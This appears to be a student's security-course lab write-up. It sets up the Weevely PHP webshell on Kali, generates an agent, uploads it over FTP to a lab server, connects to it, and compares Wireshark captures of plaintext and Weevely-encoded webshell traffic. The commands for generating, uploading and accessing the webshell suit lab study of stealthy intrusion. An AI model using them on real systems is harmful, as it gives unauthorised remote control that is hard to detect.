Table of Contents:
* Intro
  * [Overview and Goals](#overview-and-goals)
* Technical Content
  * [Wireshark Capture of Traditional Webshell](#wireshark-capture-of-traditional-webshell)
  * [Fixing Weevely](#fixing-weevely)
  * [Creating an Agent on Weevely](#creating-an-agent-on-weevely)
  * [Wireshark Capture of Weevely Dump](#wireshark-capture-of-weevely-dump)
* Conclusion
  * [Troubleshooting](#troubleshooting)
  * [Reflection](#reflection)
***
#### Overview and Goals
Webshells used during [Exploiting Pippin](https://github.com/rune-seregina/sec335-sp26/wiki/Mod-7-%E2%80%90-Exploiting-Pippin) are effective but not stealthy, because basic Intrusion Detection or Prevention Systems will easily detect them. Tools like Weevely give a more stealthy approach.
***
#### Wireshark Capture of Traditional Webshell
* <img width="611" height="492" alt="image" src="https://github.com/user-attachments/assets/1b380d20-0c18-4eba-b07b-834c7a61ddf5" />

  * The TCP stream shows plaintext commands and outputs
***
#### Fixing Weevely
* Guide: https://medium.com/@hackmyth24/fixing-weevely-on-kali-linux-python-3-13-complete-guide-d3c76ddd476d
```
sudo mkdir /opt/weevely
sudo chown champuser:champuser /opt/weevely
cp -r /usr/share/weevely /opt/weevely/weevely-src
cd /opt/weevely
python3 -m venv .venv
source .venv/bin/activate
pip install mako pyyaml PySocks python-dateutil telnetlib3 setuptools prettytable
echo "import telnetlib3 as telnetlib" > .venv/lib/python3.13/site-packages/telnetlib.py
sudo nano /usr/local/bin/weevely-fixed

#!/bin/bash
source /opt/weevely/.venv/bin/activate
python -W ignore /opt/weevely/weevely-src/weevely.py "$@"

sudo chmod +x /usr/local/bin/weevely-fixed
```
* Usage: weevely-fixed <URL> <password>
***
#### Creating an Agent on Weevely
* Format: `weevely generate (password) (filename, specify directory)`
  * `weevely generate 1Tookie rune.php`
* Upload to vulnerable server
  * [FTP guide](https://github.com/rune-seregina/sec335-sp26/wiki/Mod-7-%E2%80%90-Exploiting-Pippin#ftp)
    * `put rune.php ./upload/rune.php`
* Access target using Weevely
  * `weevely-fixed http://10.0.5.25/upload/rune.php 1Tookie`
    * <img width="610" height="279" alt="image" src="https://github.com/user-attachments/assets/3df6f281-64f6-4c25-a4a0-e9b51ca0864f" />
***
#### Wireshark Capture of Weevely Dump
* <img width="931" height="541" alt="image" src="https://github.com/user-attachments/assets/9a83a13e-63a9-47ce-bffd-7950ace44585" />
  
  * The TCP stream is not in plaintext
***
#### Troubleshooting
No real troubleshooting - Weevely setup was confusing at first but the guide was pretty in-depth so it was not too bad.
***
#### Reflection
This was a real LEVEL UP!! From previous experience with web shells as I've only ever touched the most simple basic PHP webshell.